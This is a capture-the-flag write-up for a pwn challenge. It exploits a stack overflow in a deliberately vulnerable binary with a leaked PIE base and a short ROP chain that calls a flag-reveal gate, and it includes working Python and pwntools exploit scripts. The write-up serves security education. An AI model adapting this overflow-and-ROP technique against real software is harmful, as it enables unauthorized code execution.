# Return to Sender — Solution

**Category:** Pwn | **Points:** 400 | **Difficulty:** medium-hard | **Type:** DynamicContainer (TCP; participant binary `return_to_sender`, Linux x86-64 ELF, static-PIE, stripped, NX on, **no stack canary**; organizer source `return_to_sender.c` is in this folder for reference)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hexadecimal characters}`. On success the service prints `[recovery] authorization accepted` and then the flag, which it reads from `/run/challenge/flag`.

---

## Vulnerability / Concept

**Stack buffer overflow → ROP (return-oriented programming) with a PIE base leak.**

- `process_request()` reads **104 bytes** into a **64-byte** stack buffer. The extra 40 bytes overwrite the saved RBP (8) and the return address (8), plus 24 more bytes of stack. That is enough for a 4-qword ROP chain.
- NX is on, so we cannot run shellcode. We reuse code that is already in the binary instead (the README's hint: *"using code already present in the executable"*):
  - `alignment_return`: a bare `ret` (keeps the stack 16-byte aligned)
  - `argument_loader`: `pop rdi ; ret` (puts our value into the 1st argument register)
  - `restore_gate(uint64_t code)`: calls `reveal_flag()` if `code == 0x4255524151524553` (ASCII `"BURAQRES"`)
- PIE randomises addresses, but the banner prints `Build reference: 0x…`, which is the **runtime address of `main`**. Every gadget sits at a fixed offset from `main`.

### Vulnerable code (`return_to_sender.c`)

```c
__attribute__((naked)) void alignment_return(void) { __asm__("ret"); }
__attribute__((naked)) void argument_loader(void)  { __asm__("pop %rdi\nret"); }
void restore_gate(uint64_t code) {
    if (code == 0x4255524151524553ULL) reveal_flag();        // "BURAQRES"
    else puts("[backup] restore token rejected");
}
static void process_request(void) {
    char request[64];
    puts("[backup] Send restore request:");
    read_exact(request, 104);                                // 104 > 64  -> overflow
    puts("[backup] Request queued.");
}
int main(void) {
    ...
    printf("Build reference: %p\n", (void *)&main);          // PIE leak
    ...
    if (choice[0] == '1') process_request();
}
```

### Addresses in the binary (static analysis, file vaddrs)

| Symbol | Address | Offset from `main` | How to find it in the stripped binary |
|---|---|---|---|
| `alignment_return` (`ret`) | `0x214c0` | **−352** (−0x160) | `c3` just before the `pop rdi` stub |
| `argument_loader` (`pop rdi; ret`) | `0x214d0` | **−336** (−0x150) | bytes `5f c3` |
| `restore_gate` | `0x214e0` | **−320** (−0x140) | function with `movabs rax, 0x4255524151524553` |
| `reveal_flag` | `0x21520` | −256 (−0x100) | `call` target inside `restore_gate` |
| `main` | `0x21620` | 0 | `lea rsi,[rip-0x2e]` next to the "Build reference" `printf` |
| `process_request` | `0x21770` | +336 | `sub rsp,0x40; lea rdi,[rbp-0x40]; mov esi,0x68; call read_exact` |

`process_request` disassembly (it has no canary, since there is no `fs:0x28` access):

```
push rbp ; mov rbp,rsp ; sub rsp,0x40
lea  rdi,[rbp-0x40]        ; request = rbp-64
mov  esi,0x68              ; 104 bytes
call read_exact            ; read(0, ...) until exactly 104 bytes arrive
...
add  rsp,0x40 ; pop rbp ; ret
```

### Stack layout during the overflow

```
rbp-0x40  ┌─────────────────────────┐  <- request[0]
          │ 64 bytes  'A' * 64      │
rbp+0x00  ├─────────────────────────┤
          │ saved RBP  'B' * 8      │
rbp+0x08  ├─────────────────────────┤
          │ ret addr -> main-352    │  ret            (stack alignment)
rbp+0x10  │            main-336     │  pop rdi ; ret
rbp+0x18  │  0x4255524151524553     │  -> rdi = "BURAQRES"
rbp+0x20  │            main-320     │  restore_gate(rdi)
rbp+0x28  └─────────────────────────┘  = 104 bytes total
```

---

## Step-by-step Procedure

1. **Check the protections.** `checksec return_to_sender` → PIE, NX, no canary (or confirm in the disassembly: no `fs:0x28` in `process_request`).
2. **Find the overflow.** In `process_request`, the buffer is at `rbp-0x40` (64 bytes) and `read_exact` is asked for `0x68` = 104 bytes. Offset to the saved return address = 64 + 8 = **72**.
3. **Locate the helpers** and compute their offsets from `main` (table above): `ret` = main−352, `pop rdi; ret` = main−336, `restore_gate` = main−320. The magic argument is `0x4255524151524553`, the constant compared in `restore_gate`.
4. **Connect and parse the leak.** Read until `Selection: `. Extract `Build reference: 0x…` → `main_addr`.
5. **Select option 1.** Send `1\n` and wait for `[backup] Send restore request:`. Waiting matters: `read_exact` uses raw `read(0, …)`, so the menu input and the payload should arrive as separate sends.
6. **Send exactly 104 bytes:** `'A'*64 + 'B'*8 + p64(main-352) + p64(main-336) + p64(0x4255524151524553) + p64(main-320)`. Do not add a newline, because `read_exact` blocks until it has 104 bytes and anything extra is ignored.
7. **Read the output:** `[backup] Request queued.`, then `process_request` returns into the chain: `ret` → `pop rdi` → `restore_gate("BURAQRES")` → `reveal_flag()` → the flag.

---

## Key Insight

> The binary leaks `&main`, so PIE adds nothing: every gadget is `main + constant`. The author planted a `pop rdi; ret` and a bare `ret` next to `restore_gate`, and the 40 overflow bytes exactly fit `saved RBP + 4 qwords`: an alignment `ret`, `pop rdi`, the magic code, and the gate.

Why the extra `ret`: when `process_request` returns, RSP is 16-byte aligned, and one extra 8-byte pop restores the usual "RSP ≡ 8 (mod 16) at function entry" ABI state before `restore_gate` is called, so SSE instructions (`movaps`) in libc do not fault. In our local test the chain also worked without it, but keep it as the robust choice. Jumping straight to `reveal_flag` (`ret` + `main-256`) also reached the flag routine locally. That skips the check entirely.

---

## Payload / Commands

### Payload layout (104 bytes)

```
41 x 64                                    request[64]
42 x 8                                     saved RBP
p64(main - 0x160)                          ret
p64(main - 0x150)                          pop rdi ; ret
53 45 52 51 41 52 55 42                    0x4255524151524553 ("BURAQRES" LE)
p64(main - 0x140)                          restore_gate
```

Worked example (leak `Build reference: 0x7bfe67a5d620` from our local run, so main = `0x7bfe67a5d620`):

```
ret          = 0x7bfe67a5d4c0 -> c0d4a567fe7b0000
pop rdi;ret  = 0x7bfe67a5d4d0 -> d0d4a567fe7b0000
magic        =                  5345525141525542
restore_gate = 0x7bfe67a5d4e0 -> e0d4a567fe7b0000
```

The leak changes on every connection, so always rebuild the chain from the current banner.

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys, re

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8206
p64 = lambda x: struct.pack("<Q", x)

def recv_until(s, marker):
    buf = b""
    while marker not in buf:
        chunk = s.recv(4096)
        if not chunk: break
        buf += chunk
    return buf

s = socket.create_connection((HOST, PORT))
banner = recv_until(s, b"Selection: ").decode()
main_addr = int(re.search(r"Build reference: (0x[0-9a-f]+)", banner).group(1), 16)
print(f"[*] main @ {main_addr:#x}")

RET          = main_addr - 352     # alignment_return: ret
POP_RDI      = main_addr - 336     # argument_loader:  pop rdi ; ret
RESTORE_GATE = main_addr - 320     # restore_gate(code)
MAGIC        = 0x4255524151524553  # "BURAQRES"

s.sendall(b"1\n")
recv_until(s, b"restore request:")

payload  = b"A" * 64 + b"B" * 8
payload += p64(RET) + p64(POP_RDI) + p64(MAGIC) + p64(RESTORE_GATE)
assert len(payload) == 104
s.sendall(payload)

print(recv_until(s, b"}").decode(errors="replace"))
s.close()
```

Run: `python3 exploit.py HOST PORT`

### pwntools version

```python
from pwn import *
io = remote(HOST, PORT)
io.recvuntil(b"Build reference: ")
main = int(io.recvline(), 16)
io.sendlineafter(b"Selection: ", b"1")
io.recvuntil(b"restore request:\n")
io.send(flat(b"A" * 72, main - 352, main - 336, 0x4255524151524553, main - 320))
print(io.recvall(timeout=3).decode())
```

---

## Verification

1. **Local test** (Linux/WSL): we ran the chain above against the provided binary. Output:
   ```
   [backup] Request queued.
   [service] recovery material unavailable
   ```
   The second line is printed **inside `reveal_flag()`** when `/run/challenge/flag` is missing, which proves control reached the gate with the right code. To see a real flag locally:
   `sudo mkdir -p /run/challenge && echo 'PCC{TEST}' | sudo tee /run/challenge/flag`, then rerun. Our local run with the file present printed `[recovery] authorization accepted` and then `PCC{TEST}`.
2. **Failure messages tell you what went wrong:**
   - `[backup] restore token rejected`: `restore_gate` was reached but RDI was wrong (check the magic's endianness and the `pop rdi` offset).
   - The session hangs after the prompt: fewer than 104 bytes were sent.
   - The connection closes with nothing after `Request queued.`: a wrong offset (crash). Recheck the −352/−336/−320 deltas against `main`.
3. **Live:** the flag line is `<PREFIX>{` + 64 uppercase hex + `}`. Submit it on the platform.
